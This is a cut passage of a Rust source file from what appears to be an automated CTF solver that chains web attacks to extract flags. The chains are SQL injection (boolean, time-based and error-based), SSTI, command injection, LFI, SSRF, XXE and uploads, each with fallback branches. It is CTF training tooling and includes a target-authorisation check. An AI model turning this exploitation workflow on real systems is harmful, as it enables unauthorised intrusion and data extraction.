                    return self.stage_union_probe();
                }
                return self.decision_orderby_failed(&rec);
            }
            "union_probe" => {
                if rec.status == "ok" && self.ws.facts.get("sqli.echo_col").is_some() {
                    let _ = self.ws.save_state();
                    return self.stage_extract();
                }
                return self.decision_union_failed(&rec);
            }
            "err_payload" => {
                let options = vec![
                    BranchOption {
                        id: "err-extract-flag".into(),
                        label: "报错注入取 flag".into(),
                        detail: "err_payload 探测完成后，用 err_extract --what flag 直接取 flag".into(),
                        action: BranchAction {
                            tool: Some("err_extract".into()),
                            overrides: BTreeMap::from([("what".to_string(), Value::String("flag".into()))]),
                            note: None,
                        },
                    },
                    BranchOption {
                        id: "bool-compare".into(),
                        label: "布尔盲注判据".into(),
                        detail: "没有报错回显时改走布尔盲注".into(),
                        action: BranchAction {
                            tool: Some("bool_compare".into()),
                            overrides: BTreeMap::new(),
                            note: None,
                        },
                    },
                    BranchOption {
                        id: "time-calibrate".into(),
                        label: "时间盲注校准".into(),
                        detail: "完全无回显时改走时间盲注".into(),
                        action: BranchAction {
                            tool: Some("time_calibrate".into()),
                            overrides: BTreeMap::new(),
                            note: None,
                        },
                    },
                ];
                return self.build_decision(
                    "after_err_payload",
                    "branch",
                    "报错注入探测完成",
                    "err_payload 未直接产出 flag，选择下一步路线",
                    options,
                );
            }
            "bool_compare" => {
                let options = vec![
                    BranchOption {
                        id: "bool-engine-flag".into(),
                        label: "布尔盲注取 flag".into(),
                        detail: "用 bool_engine 逐位问 flag".into(),
                        action: BranchAction {
                            tool: Some("bool_engine".into()),
                            overrides: BTreeMap::from([
                                (
                                    "sql".to_string(),
                                    Value::String("(SELECT flag FROM users LIMIT 1)".into()),
                                ),
                                ("true".to_string(), Value::String("OK".into())),
                                ("false".to_string(), Value::String("FAIL".into())),
                            ]),
                            note: Some("表/列名可按实际修改".into()),
                        },
                    },
                    BranchOption {
                        id: "time-calibrate".into(),
                        label: "时间盲注校准".into(),
                        detail: "布尔判据不明显时改时间盲注".into(),
                        action: BranchAction {
                            tool: Some("time_calibrate".into()),
                            overrides: BTreeMap::new(),
                            note: None,
                        },
                    },
                    BranchOption {
                        id: "err-extract-flag".into(),
                        label: "报错注入取 flag".into(),
                        detail: "同时尝试报错回显路线".into(),
                        action: BranchAction {
                            tool: Some("err_extract".into()),
                            overrides: BTreeMap::from([("what".to_string(), Value::String("flag".into()))]),
                            note: None,
                        },
                    },
                ];
                return self.build_decision(
                    "after_bool_compare",
                    "branch",
                    "布尔判据探测完成",
                    "bool_compare 已执行，选择下一步路线",
                    options,
                );
            }
            "time-calibrate" => {
                let options = vec![
                    BranchOption {
                        id: "time-engine-flag".into(),
                        label: "时间盲注取 flag".into(),
                        detail: "用 time_engine --what flag 逐位取 flag".into(),
                        action: BranchAction {
                            tool: Some("time_engine".into()),
                            overrides: BTreeMap::from([("what".to_string(), Value::String("flag".into()))]),
                            note: None,
                        },
                    },
                    BranchOption {
                        id: "bool-compare".into(),
                        label: "布尔盲注判据".into(),
                        detail: "改走布尔盲注".into(),
                        action: BranchAction {
                            tool: Some("bool_compare".into()),
                            overrides: BTreeMap::new(),
                            note: None,
                        },
                    },
                    BranchOption {
                        id: "err-extract-flag".into(),
                        label: "报错注入取 flag".into(),
                        detail: "尝试报错回显路线".into(),
                        action: BranchAction {
                            tool: Some("err_extract".into()),
                            overrides: BTreeMap::from([("what".to_string(), Value::String("flag".into()))]),
                            note: None,
                        },
                    },
                ];
                return self.build_decision(
                    "after_time_calibrate",
                    "branch",
                    "时间盲注校准完成",
                    "time_calibrate 已执行，选择下一步路线",
                    options,
                );
            }
            _ => {}
        }
        let tried = vec![option_id];
        self.decision_branch_failed(&opt.label, &rec, &tried)
    }

    // ------------------------------------------------------------------
    // beta2：Web 全链（SSTI / 命令注入 / LFI / SSRF / XXE / 上传 / 无字母数字 + 盲注全自动）
    // ------------------------------------------------------------------

    /// 通用 Web 一把梭入口：chain 决定链路，options 是用户覆盖（cmd/file/target/payload/sql/seconds...）。
    pub fn oneclick_web(
        &mut self,
        chain: &str,
        url: &str,
        param: Option<&str>,
        quote: Option<&str>,
        comment: Option<&str>,
        options: Option<&Map<String, Value>>,
    ) -> SqliOutcome {
        let chain = chain.trim();
        let chain = if chain.is_empty() { "sqli" } else { chain };
        if chain == "sqli" {
            self.active_chain = Some("sqli".into());
            self.tried_options.clear();
            self.web_options = options.cloned().unwrap_or_default();
            return self.oneclick_sqli(url, param, quote, comment);
        }
        const CHAINS: [&str; 14] = ["sqli_bool", "sqli_time", "sqli_err", "xss", "ssti", "cmd", "lfi", "ssrf", "xxe", "upload", "noalnum", "nosql", "crlf", "hdr"];
        if !CHAINS.contains(&chain) {
            return SqliOutcome::Failed {
                message: format!("未知 Web 链：{chain}（可选：sqli / {}）", CHAINS.join(" / ")),
            };
        }
        let url = url.trim();
        if url.is_empty() {
            return SqliOutcome::Failed {
                message: "请先填写目标 URL（例如 http://127.0.0.1:8899/vuln/ssti?name=guest）".into(),
            };
        }
        let parsed = match Url::parse(url) {
            Ok(u) => u,
            Err(e) => return SqliOutcome::Failed { message: format!("URL 解析失败：{e}") },
        };
        let qs: Vec<(String, String)> = parsed
            .query_pairs()
            .map(|(k, v)| (k.to_string(), v.to_string()))
            .collect();
        let param_val = param
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty())
            .or_else(|| qs.first().map(|(k, _)| k.clone()));
        let needs_query_param = !matches!(chain, "upload" | "xxe");
        if param_val.is_none() && needs_query_param {
            return SqliOutcome::Failed {
                message: "URL 里没有查询参数，请用参数输入框指定注入参数名（如 name / host / id / code）".into(),
            };
        }
        let base = param_val
            .as_ref()
            .and_then(|p| qs.iter().find(|(k, _)| k == p).map(|(_, v)| v.clone()))
            .filter(|v| !v.is_empty())
            .unwrap_or_else(|| "1".into());
        let base_is_numeric = !base.is_empty()
            && base.chars().all(|c| c.is_ascii_digit() || c == '-')
            && base.chars().any(|c| c.is_ascii_digit());
        let default_quote = if chain == "sqli_err" && base_is_numeric { "" } else { "'" };
        let quote_val = quote.unwrap_or(default_quote).to_string();
        let comment_val = comment.filter(|s| !s.is_empty()).unwrap_or("-- -").to_string();

        self.ws.plan = None;
        self.active_chain = Some(chain.to_string());
        self.tried_options.clear();
        self.web_options = options.cloned().unwrap_or_default();
        self.start_wall_budget();
        self.ws.decision = None;
        self.pending.clear();
        self.ws.facts.set("target.url", url, "user");
        if let Some(p) = &param_val {
            self.ws.facts.set("target.param", p, "user");
        }
        self.ws.facts.set("target.base", &base, "user");
        self.ws.facts.set("target.quote", &quote_val, "user");
        self.ws.facts.set("target.comment", &comment_val, "user");
        self.ws.facts.set("web.chain", chain, "user");
        let _ = self.ws.save_state();

        let decision = self.ws.policy.check(url, true);
        if !decision.is_allowed() {
            return SqliOutcome::NeedsAuth {
                auth: decision,
                message: "目标尚未授权：确认后会把该 host 加入当前工作区白名单（仅本工作区有效）".into(),
            };
        }
        match chain {
            "sqli_bool" => self.stage_bool_compare(true),
            "sqli_time" => self.stage_time_calibrate(true),
            "sqli_err" => self.stage_err_payload(true),
            _ => self.stage_web_scan(chain, Map::new()),
        }
    }

    pub(crate) fn finish_flag(&mut self, flag: &str, message: String) -> SqliOutcome {
        self.ws.decision = None;
        self.pending.clear();
        self.ws.facts.set("web.flag", flag, "solver");
        let _ = self.ws.save_state();
        SqliOutcome::FlagFound {
            flag: flag.to_string(),
            message,
        }
    }

    pub(crate) fn filter_options(&self, tool_id: &str) -> Map<String, Value> {
        let known: Vec<String> = self
            .runner
            .manifest
            .tool(tool_id)
            .map(|t| t.args.iter().map(|a| a.key.clone()).collect())
            .unwrap_or_default();
        let mut out = Map::new();
        for (k, v) in &self.web_options {
            if known.contains(k) {
                out.insert(k.clone(), v.clone());
            }
        }
        out
    }

    fn exploit_overrides(&self, chain: &str) -> Map<String, Value> {
        let spec = chain_spec(chain);
        let mut ov = self.filter_options(spec.exploit);
        for (k, v) in spec.defaults {
            if !ov.contains_key(*k) {
                ov.insert((*k).to_string(), Value::String((*v).to_string()));
            }
        }
        ov
    }

    // ---- 布尔盲注全自动 ----

    pub(crate) fn stage_bool_compare(&mut self, allow_retry: bool) -> SqliOutcome {
        let rec = match self.run_step("bool_compare", Map::new()) {
            Ok(r) => r,
            Err(out) => return out,
        };
        if self.ws.facts.get("sqli.bool_true").is_some() {
            return self.stage_bool_engine();
        }
        let quote_now = self.ws.facts.get("target.quote").unwrap_or("'").to_string();
        if allow_retry && !quote_now.is_empty() {
            // 数字型注入点：自动清空引号重试一次（无需用户点分支）
            self.ws.facts.set("target.quote", "", "solver");
            return self.stage_bool_compare(false);
        }
        self.decision_bool_empty(&rec)
    }

    pub(crate) fn stage_bool_engine(&mut self) -> SqliOutcome {
        let mut ov = self.filter_options("bool_engine");
        if !ov.contains_key("sql") {
            ov.insert(
                "sql".into(),
                Value::String("(SELECT flag FROM users LIMIT 1)".into()),
            );
        }
        let rec = match self.run_step("bool_engine", ov) {
            Ok(r) => r,
            Err(out) => return out,
        };
        if let Some(flag) = rec.flag.clone() {
            return self.finish_flag(&flag, "布尔盲注已自动逐位取出 flag，可导出 exp.py / writeup.md / 做题包 zip".into());
        }
        self.decision_bool_no_flag(&format!(
            "bool_engine 未取到 flag（状态 {}）：可能子查询表/列不对，或页面判据太弱",
            rec.status
        ))
    }

    fn decision_bool_empty(&mut self, rec: &RunRecord) -> SqliOutcome {
        let reason = format!(
            "bool_compare 没找到稳定的真/假响应（状态 {}）：可能完全无回显或 WAF 拦截",
            rec.status
        );
        let options = self.filter_tried(vec![
            BranchOption {
                id: "time-calibrate".into(),
                label: "改走时间盲注".into(),
                detail: "页面没有真假差异时，用 time_calibrate 校准 sleep 延迟".into(),
                action: BranchAction { tool: Some("time_calibrate".into()), overrides: BTreeMap::new(), note: None },
            },
            BranchOption {
                id: "err-extract-flag".into(),
                label: "报错注入取 flag".into(),
                detail: "试试 extractvalue/updatexml 报错回显".into(),
                action: BranchAction {
                    tool: Some("err_extract".into()),
                    overrides: BTreeMap::from([("what".to_string(), Value::String("flag".into()))]),
                    note: None,
                },
            },
            BranchOption {
                id: "flag-hunt".into(),
                label: "flag_hunt 全量扫".into(),
                detail: "用 v1 的 flag_hunt 扫常见表/列".into(),
                action: BranchAction {
                    tool: Some("flag_hunt".into()),
                    overrides: BTreeMap::from([("max-cols".to_string(), Value::String("20".into()))]),
                    note: None,
                },
            },
        ]);
        if options.len() < 2 {
            return SqliOutcome::Done { message: format!("{reason}；预设分支已尝试完，可手动换链或调整参数") };
        }
        self.build_decision("bool_compare_empty", "bool_compare", "布尔判据探测失败", &reason, options)
    }

    fn decision_bool_no_flag(&mut self, reason: &str) -> SqliOutcome {
        let options = self.filter_tried(vec![
            BranchOption {
                id: "time-calibrate".into(),
                label: "改走时间盲注".into(),
                detail: "布尔注入取不到/太慢时，用 sleep 时间差逐位取 flag".into(),
                action: BranchAction { tool: Some("time_calibrate".into()), overrides: BTreeMap::new(), note: None },
            },
            BranchOption {
                id: "err-extract-flag".into(),
                label: "报错注入取 flag".into(),
                detail: "err_extract --what flag".into(),
                action: BranchAction {
                    tool: Some("err_extract".into()),
                    overrides: BTreeMap::from([("what".to_string(), Value::String("flag".into()))]),
                    note: None,
                },
            },
            BranchOption {
                id: "flag-hunt".into(),
                label: "flag_hunt 全量扫".into(),
                detail: "flag_hunt 再扫常见表/列".into(),
                action: BranchAction {
                    tool: Some("flag_hunt".into()),
                    overrides: BTreeMap::from([("max-cols".to_string(), Value::String("20".into()))]),
                    note: None,
                },
            },
        ]);
        if options.len() < 2 {
            return SqliOutcome::Done { message: format!("{reason}；预设分支已尝试完，可手动调整参数") };
        }
        self.build_decision("bool_no_flag", "bool_engine", "布尔盲注未命中 flag", reason, options)
    }

    // ---- 时间盲注全自动 ----

    pub(crate) fn stage_time_calibrate(&mut self, allow_retry: bool) -> SqliOutcome {
        let ov = self.filter_options("time_calibrate");
        let rec = match self.run_step("time_calibrate", ov) {
            Ok(r) => r,
            Err(out) => return out,
        };
        if self.ws.facts.get("sqli.time_threshold").is_some()
            && self.ws.facts.get("sqli.time_sleep").is_some()
        {
            return self.stage_time_engine(allow_retry);
        }
        let quote_now = self.ws.facts.get("target.quote").unwrap_or("'").to_string();
        if allow_retry && !quote_now.is_empty() {
            self.ws.facts.set("target.quote", "", "solver");
            return self.stage_time_calibrate(false);
        }
        self.decision_time_calibrate_failed(&rec)
    }

    pub(crate) fn stage_time_engine(&mut self, allow_retry: bool) -> SqliOutcome {
        let mut ov = self.filter_options("time_engine");
        if !ov.contains_key("what") && !ov.contains_key("sql") {
            ov.insert("what".into(), Value::String("flag".into()));
        }
        let rec = match self.run_step("time_engine", ov) {
            Ok(r) => r,
            Err(out) => return out,
        };
        if let Some(flag) = rec.flag.clone() {
            return self.finish_flag(&flag, "时间盲注已自动逐位取出 flag，可导出 exp.py / writeup.md / 做题包 zip".into());
        }
        let value_empty = rec
            .json
            .as_ref()
            .and_then(|j| j.get("value"))
            .and_then(|v| v.as_str())
            .map(|s| s.is_empty())
            .unwrap_or(true);
        let quote_now = self.ws.facts.get("target.quote").unwrap_or("'").to_string();
        if allow_retry && value_empty && !quote_now.is_empty() {
            // 数字型注入点：自动清空引号重新校准 + 提取
            self.ws.facts.set("target.quote", "", "solver");
            return self.stage_time_calibrate(false);
        }
        self.decision_time_no_flag(&format!(
            "time_engine 未取到 flag（状态 {}）：可能子查询表/列不对、阈值不合适或 sleep 未生效",
            rec.status
        ))
    }

    fn decision_time_calibrate_failed(&mut self, rec: &RunRecord) -> SqliOutcome {
        let reason = format!(
            "time_calibrate 没找到可用的 sleep 延迟（状态 {}）：可能数字型/字符型引号不匹配或被过滤",
            rec.status
        );
        let options = self.filter_tried(vec![
            BranchOption {
                id: "numeric-quote".into(),
                label: "数字型重试（quote 置空）".into(),
                detail: "清空闭合引号重新校准时间盲注".into(),
                action: BranchAction {
                    tool: Some("time_calibrate".into()),
                    overrides: BTreeMap::from([("quote".to_string(), Value::String("".into()))]),
                    note: None,
                },
            },
            BranchOption {
                id: "bool-compare".into(),
                label: "改走布尔盲注".into(),
                detail: "bool_compare 找页面真假响应".into(),
                action: BranchAction { tool: Some("bool_compare".into()), overrides: BTreeMap::new(), note: None },
            },
            BranchOption {
                id: "err-extract-flag".into(),
                label: "报错注入取 flag".into(),
                detail: "err_extract --what flag".into(),
                action: BranchAction {
                    tool: Some("err_extract".into()),
                    overrides: BTreeMap::from([("what".to_string(), Value::String("flag".into()))]),
                    note: None,
                },
            },
        ]);
        if options.len() < 2 {
            return SqliOutcome::Done { message: format!("{reason}；预设分支已尝试完，可手动调整参数") };
        }
        self.build_decision("time_calibrate_failed", "time_calibrate", "时间盲注校准失败", &reason, options)
    }

    fn decision_time_no_flag(&mut self, reason: &str) -> SqliOutcome {
        let quote_now = self.ws.facts.get("target.quote").unwrap_or("").to_string();
        let mut cands = Vec::new();
        if !quote_now.is_empty() {
            cands.push(BranchOption {
                id: "numeric-quote-retry".into(),
                label: "数字型重试（quote 置空）".into(),
                detail: "清空闭合引号重新校准并再跑时间盲注".into(),
                action: BranchAction {
                    tool: Some("time_calibrate".into()),
                    overrides: BTreeMap::from([("quote".to_string(), Value::String("".into()))]),
                    note: None,
                },
            });
        }
        cands.push(BranchOption {
            id: "bool-compare".into(),
            label: "改走布尔盲注".into(),
            detail: "bool_compare 找页面真假响应后自动逐位取 flag".into(),
            action: BranchAction { tool: Some("bool_compare".into()), overrides: BTreeMap::new(), note: None },
        });
        cands.push(BranchOption {
            id: "err-extract-flag".into(),
            label: "报错注入取 flag".into(),
            detail: "err_extract --what flag".into(),
            action: BranchAction {
                tool: Some("err_extract".into()),
                overrides: BTreeMap::from([("what".to_string(), Value::String("flag".into()))]),
                note: None,
            },
        });
        let options = self.filter_tried(cands);
        if options.len() < 2 {
            return SqliOutcome::Done { message: format!("{reason}；预设分支已尝试完，可手动调整参数") };
        }
        self.build_decision("time_no_flag", "time_engine", "时间盲注未命中 flag", reason, options)
    }

    // ---- 报错注入全自动（sqli_err） ----

    /// 归一化 err_payload 产出的函数 tag（如 mysql-extractvalue → extractvalue）。
    fn normalize_err_fact(&mut self) -> String {
        let raw = self.ws.facts.get("sqli.err_func").unwrap_or("").to_string();
        if raw.is_empty() {
            return String::new();
        }
        if let Some(short) = normalize_err_func(&raw) {
            if short != raw {
                self.ws.facts.set("sqli.err_tag", raw, "err_payload");
                self.ws.facts.set("sqli.err_func", short, "solver");
            }
            short.to_string()
        } else {
            self.ws.facts.set("sqli.err_tag", raw, "err_payload");
            String::new()
        }
    }

    pub(crate) fn stage_err_payload(&mut self, allow_retry: bool) -> SqliOutcome {
        let ov = self.filter_options("err_payload");
        let rec = match self.run_step("err_payload", ov) {
            Ok(r) => r,
            Err(out) => return out,
        };
        let hit = rec.facts_written.iter().any(|k| k == "sqli.err_func")
            || rec
                .json
                .as_ref()
                .and_then(|j| j.get("hits"))
                .and_then(|v| v.as_array())
                .map(|a| !a.is_empty())
                .unwrap_or(false);
        if hit {
            self.normalize_err_fact();
            return self.stage_err_extract();
        }
        let quote_now = self.ws.facts.get("target.quote").unwrap_or("'").to_string();
        if allow_retry && !quote_now.is_empty() {
            // 数字型注入点：自动清空引号重试一次（无需用户点分支）
            self.ws.facts.set("target.quote", "", "solver");
            return self.stage_err_payload(false);
        }
        self.decision_err_probe_failed(&rec)
    }

    pub(crate) fn stage_err_extract(&mut self) -> SqliOutcome {
        let func = self.normalize_err_fact();
        let mut ov = self.filter_options("err_extract");
        if !ov.contains_key("what") && !ov.contains_key("sql") {
            ov.insert("what".into(), Value::String("flag".into()));
        }
        if !ov.contains_key("func") {
            let chosen = if func.is_empty() { "auto".to_string() } else { func };
            ov.insert("func".into(), Value::String(chosen));
        }
        if !ov.contains_key("max") {
            // manifest 契约里 max 默认 20 偏小：长 flag 可能超过 30 字符，这里显式放宽到 600
            ov.insert("max".into(), Value::String("600".into()));
        }
        let rec = match self.run_step("err_extract", ov.clone()) {
            Ok(r) => r,
            Err(out) => return out,
        };
        if let Some(flag) = rec.flag.clone() {
            return self.finish_flag(
                &flag,
                "报错注入已自动分段取出 flag，可导出 exp.py / writeup.md / 做题包 zip".into(),
            );
        }
        // 指定函数取不到时，用 auto 兜底试一轮（最多一次）
        let cur_func = ov.get("func").and_then(|v| v.as_str()).unwrap_or("auto").to_string();
        if cur_func != "auto" {
            let mut ov_auto = ov.clone();
            ov_auto.insert("func".into(), Value::String("auto".into()));
            let rec_auto = match self.run_step("err_extract", ov_auto) {
                Ok(r) => r,
                Err(out) => return out,
            };
            if let Some(flag) = rec_auto.flag.clone() {
                return self.finish_flag(
                    &flag,
                    "报错注入（自动切换报错函数）已取出 flag，可导出 exp.py / writeup.md / 做题包 zip".into(),
                );
            }
        }
        self.decision_err_no_flag(&format!(
            "err_extract 未取到 flag（状态 {}）：可能子查询表/列不对或报错回显被过滤",
            rec.status
        ))
    }

    pub(crate) fn decision_err_probe_failed(&mut self, rec: &RunRecord) -> SqliOutcome {
        let reason = format!(
            "err_payload 没发现可用报错回显（状态 {}）：若不返回 SQL 报错、被模板吞掉或引号不匹配，可清空引号重试或改走盲注",
            rec.status
        );
        let quote_now = self.ws.facts.get("target.quote").unwrap_or("").to_string();
        let mut cands = Vec::new();
        if !quote_now.is_empty() {
            cands.push(BranchOption {
                id: "numeric-quote".into(),
                label: "数字型重试（quote 置空）".into(),
                detail: "清空闭合引号重新跑 err_payload 探测".into(),
                action: BranchAction {
                    tool: Some("err_payload".into()),
                    overrides: BTreeMap::from([("quote".to_string(), Value::String("".into()))]),
                    note: None,
                },
            });
        }
        cands.push(BranchOption {
            id: "bool-compare".into(),
            label: "改走布尔盲注".into(),
            detail: "没有报错回显时，用 bool_compare 找页面真假响应".into(),
            action: BranchAction { tool: Some("bool_compare".into()), overrides: BTreeMap::new(), note: None },
        });
        cands.push(BranchOption {
            id: "time-calibrate".into(),
            label: "改走时间盲注".into(),
            detail: "完全无回显时，用 time_calibrate 校准 sleep 延迟".into(),
            action: BranchAction { tool: Some("time_calibrate".into()), overrides: BTreeMap::new(), note: None },
        });
        let options = self.filter_tried(cands);
        if options.len() < 2 {
            return SqliOutcome::Done { message: format!("{reason}；预设分支已尝试完，可手动调整参数或换链") };
        }
        self.build_decision("err_probe_failed", "err_payload", "报错注入探测失败", &reason, options)
    }

    pub(crate) fn decision_err_no_flag(&mut self, reason: &str) -> SqliOutcome {
        let quote_now = self.ws.facts.get("target.quote").unwrap_or("").to_string();
        let mut cands = Vec::new();
        if !quote_now.is_empty() {
            cands.push(BranchOption {
                id: "numeric-quote".into(),
                label: "数字型重试（quote 置空）".into(),
                detail: "清空引号重新探测报错函数并取 flag".into(),
                action: BranchAction {
                    tool: Some("err_payload".into()),
                    overrides: BTreeMap::from([("quote".to_string(), Value::String("".into()))]),
                    note: None,
                },
            });
        }
        cands.push(BranchOption {
            id: "bool-compare".into(),
            label: "改走布尔盲注".into(),
            detail: "bool_compare 找页面真假响应后自动逐位取 flag".into(),
            action: BranchAction { tool: Some("bool_compare".into()), overrides: BTreeMap::new(), note: None },
        });
        cands.push(BranchOption {
            id: "time-calibrate".into(),
            label: "改走时间盲注".into(),
            detail: "time_calibrate 校准 sleep 延迟后逐位取 flag".into(),
            action: BranchAction { tool: Some("time_calibrate".into()), overrides: BTreeMap::new(), note: None },
        });
        cands.push(BranchOption {
            id: "err-extract-flag".into(),
            label: "自动换报错函数再取一次".into(),
            detail: "用 auto 模式重新跑 err_extract --what flag".into(),
            action: BranchAction {
                tool: Some("err_extract".into()),
                overrides: BTreeMap::from([
                    ("what".to_string(), Value::String("flag".into())),
                    ("func".to_string(), Value::String("auto".into())),
                ]),
                note: None,
            },
        });
        let mut options = self.filter_tried(cands);
        if options.len() > 3 {
            options.truncate(3);
        }
        if options.len() < 2 {
            return SqliOutcome::Done { message: format!("{reason}；预设分支已尝试完，可手动调整参数") };
        }
        self.build_decision("err_no_flag", "err_extract", "报错注入未命中 flag", reason, options)
    }

    // ---- 扫描 → 利用 固定链（SSTI / cmd / LFI / SSRF / XXE / upload / noalnum） ----

    pub(crate) fn stage_web_scan(&mut self, chain: &str, extra: Map<String, Value>) -> SqliOutcome {
        let spec = chain_spec(chain);
        let mut ov = self.filter_options(spec.scan);
        for (k, v) in extra {
            ov.insert(k, v);
        }
        let rec = match self.run_step(spec.scan, ov) {
            Ok(r) => r,
            Err(out) => return out,
        };
        if scan_hit(&rec) {
            if let Some(p) = self.ws.facts.get("web.param") {
                let p = p.to_string();
                if !p.is_empty() && p != "POST body" {
                    self.ws.facts.set("target.param", &p, "scan");
                }
            }
            return self.stage_web_exploit(chain);
        }
        self.decision_web_scan_no_hit(chain, &rec)
    }

    pub(crate) fn stage_web_exploit(&mut self, chain: &str) -> SqliOutcome {
        let spec = chain_spec(chain);
        let ov = self.exploit_overrides(chain);
        let rec = match self.run_step(spec.exploit, ov) {
            Ok(r) => r,
            Err(out) => return out,
        };
        if let Some(flag) = rec.flag.clone() {
            return self.finish_flag(
                &flag,
                format!("{} 链已取到 flag（扫描 → 利用全自动完成），可导出 exp.py / writeup.md / 做题包 zip", spec.title),
            );
        }
        self.decision_web_no_flag(
            chain,
            &format!("{} 未命中 flag（状态 {}）：可换备用载荷或重试", spec.exploit, rec.status),
        )
    }

    fn filter_tried(&self, cands: Vec<BranchOption>) -> Vec<BranchOption> {
        cands
            .into_iter()
            .filter(|o| !self.tried_options.contains(&o.id))
            .collect()
    }

    fn decision_web_scan_no_hit(&mut self, chain: &str, rec: &RunRecord) -> SqliOutcome {
        let spec = chain_spec(chain);
        let reason = format!(
            "{} 未命中（状态 {}，退出码 {:?}）：可能 WAF 拦了或参数不对；可选直接利用/全参数重扫/备用载荷",
            spec.scan,
            rec.status,
            rec.exit_code
        );
        let retry_ov = self.exploit_overrides(chain);
        let rescan_ov = pairs_to_overrides(spec.rescan);
        let alt_ov = pairs_to_overrides(spec.alt);
        let options = self.filter_tried(vec![
            BranchOption {
                id: "force-exploit".into(),
                label: "直接利用（默认载荷）".into(),
                detail: format!("跳过扫描，直接跑 {} 投递利用载荷", spec.exploit),
                action: BranchAction { tool: Some(spec.exploit.into()), overrides: retry_ov.into_iter().collect(), note: None },
            },
            BranchOption {
                id: "rescan-all".into(),
                label: "全参数/备用重扫".into(),
                detail: format!("用 {} 的备用参数再扫一遍", spec.scan),
                action: BranchAction { tool: Some(spec.scan.into()), overrides: rescan_ov.into_iter().collect(), note: None },
            },
            BranchOption {
                id: "alt-exploit".into(),
                label: "换一套备用利用载荷".into(),
                detail: format!("换备用参数再跑 {}", spec.exploit),
                action: BranchAction { tool: Some(spec.exploit.into()), overrides: alt_ov.into_iter().collect(), note: None },
            },
        ]);
        if options.len() < 2 {
            return SqliOutcome::Done { message: format!("{reason}；可手动填参数重试或换其它漏洞链") };
        }
        self.build_decision("scan_no_hit", spec.scan, "扫描未命中", &reason, options)
    }

    fn decision_web_no_flag(&mut self, chain: &str, reason: &str) -> SqliOutcome {
        let spec = chain_spec(chain);
        let retry_ov = self.exploit_overrides(chain);
        let alt_ov = pairs_to_overrides(spec.alt);
        let rescan_ov = pairs_to_overrides(spec.rescan);
        let options = self.filter_tried(vec![
            BranchOption {
                id: "retry-exploit".into(),
                label: "重试默认利用载荷".into(),
                detail: format!("用默认/当前参数再跑一次 {}", spec.exploit),
                action: BranchAction { tool: Some(spec.exploit.into()), overrides: retry_ov.into_iter().collect(), note: None },
            },
            BranchOption {
                id: "alt-payload".into(),
                label: "换一套备用载荷/目标".into(),
                detail: format!("换备用文件/命令/目标再跑 {}", spec.exploit),
                action: BranchAction { tool: Some(spec.exploit.into()), overrides: alt_ov.into_iter().collect(), note: None },
            },
            BranchOption {
                id: "rescan-scan".into(),
                label: "重新扫描确认".into(),
                detail: format!("再跑一次 {} 确认漏洞点", spec.scan),
                action: BranchAction { tool: Some(spec.scan.into()), overrides: rescan_ov.into_iter().collect(), note: None },
            },
        ]);
        if options.len() < 2 {
            return SqliOutcome::Done {
                message: format!("{reason}；预设方案已尝试完（{} 个），可手动改参数或在右侧直接跑脚本", spec.exploit),
            };
        }
        self.build_decision("exploit_no_flag", spec.exploit, "利用未命中 flag", reason, options)
    }

    // ---- 分支选择后的续跑 ----

    fn continue_chain_branch(
        &mut self,
        chain: &str,
        tool: &str,
        rec: &RunRecord,
        option_id: &str,
        label: &str,
    ) -> SqliOutcome {
        if chain == "sqli_bool" || chain == "sqli_time" {
            return self.continue_blind_branch(chain, tool, rec, option_id, label);
        }
        if chain == "sqli_err" {
            return self.continue_err_branch(chain, tool, rec, option_id, label);
        }
        self.continue_web_branch(chain, tool, rec, option_id, label)
    }

    fn continue_err_branch(
        &mut self,
        chain: &str,
        tool: &str,
        rec: &RunRecord,
        option_id: &str,
        label: &str,
    ) -> SqliOutcome {
        match tool {
            "err_payload" => {
                let hit = rec.facts_written.iter().any(|k| k == "sqli.err_func")
                    || rec
                        .json
                        .as_ref()
                        .and_then(|j| j.get("hits"))
                        .and_then(|v| v.as_array())
                        .map(|a| !a.is_empty())
                        .unwrap_or(false);
                if hit {
                    return self.stage_err_extract();
                }
                self.decision_err_probe_failed(rec)
            }
            "err_extract" => self.decision_err_no_flag(&format!(
                "方案「{label}」err_extract 未取到 flag（状态 {}）",
                rec.status
            )),
            _ => self.continue_blind_branch(chain, tool, rec, option_id, label),
        }
    }

    fn continue_web_branch(
        &mut self,
        chain: &str,
        tool: &str,
        rec: &RunRecord,
        _option_id: &str,
        label: &str,
    ) -> SqliOutcome {
        let spec = chain_spec(chain);
        if tool == spec.scan {
            if scan_hit(rec) {
                if let Some(p) = self.ws.facts.get("web.param") {
                    let p = p.to_string();
                    if !p.is_empty() && p != "POST body" {
                        self.ws.facts.set("target.param", &p, "scan");
                    }
                }
                return self.stage_web_exploit(chain);
            }
            return self.decision_web_scan_no_hit(chain, rec);
        }
        if tool == spec.exploit {
            return self.decision_web_no_flag(
                chain,
                &format!("方案「{label}」仍未命中 flag（状态 {}）", rec.status),
            );
        }
        // 其它工具（例如盲注链里的 err_payload/err_extract/flag_hunt/time_*）
        self.continue_blind_branch(chain, tool, rec, _option_id, label)
    }

    fn continue_blind_branch(
        &mut self,
        chain: &str,
        tool: &str,
        rec: &RunRecord,
        _option_id: &str,
        label: &str,
    ) -> SqliOutcome {
        match tool {
            "bool_compare" => {
                if self.ws.facts.get("sqli.bool_true").is_some() {
                    return self.stage_bool_engine();
                }
                self.decision_bool_empty(rec)
            }
            "bool_engine" => self.decision_bool_no_flag(&format!(
                "方案「{label}」bool_engine 未取到 flag（状态 {}）",
                rec.status
            )),
            "time_calibrate" => {
                if self.ws.facts.get("sqli.time_threshold").is_some()
                    && self.ws.facts.get("sqli.time_sleep").is_some()
                {
                    return self.stage_time_engine(false);
                }
                self.decision_time_calibrate_failed(rec)
            }
            "time_engine" => self.decision_time_no_flag(&format!(
                "方案「{label}」time_engine 未取到 flag（状态 {}）",
                rec.status
            )),
            "err_payload" => {
                let options = self.filter_tried(vec![
                    BranchOption {
                        id: "err-extract-flag".into(),
                        label: "报错注入取 flag".into(),
                        detail: "err_extract --what flag".into(),
                        action: BranchAction {
                            tool: Some("err_extract".into()),
                            overrides: BTreeMap::from([("what".to_string(), Value::String("flag".into()))]),
                            note: None,
                        },
                    },
                    BranchOption {
                        id: "bool-compare".into(),
                        label: "布尔盲注判据".into(),
                        detail: "bool_compare 找真假响应".into(),
                        action: BranchAction { tool: Some("bool_compare".into()), overrides: BTreeMap::new(), note: None },
                    },
                    BranchOption {
                        id: "time-calibrate".into(),
                        label: "时间盲注校准".into(),
                        detail: "time_calibrate 校准 sleep".into(),
                        action: BranchAction { tool: Some("time_calibrate".into()), overrides: BTreeMap::new(), note: None },
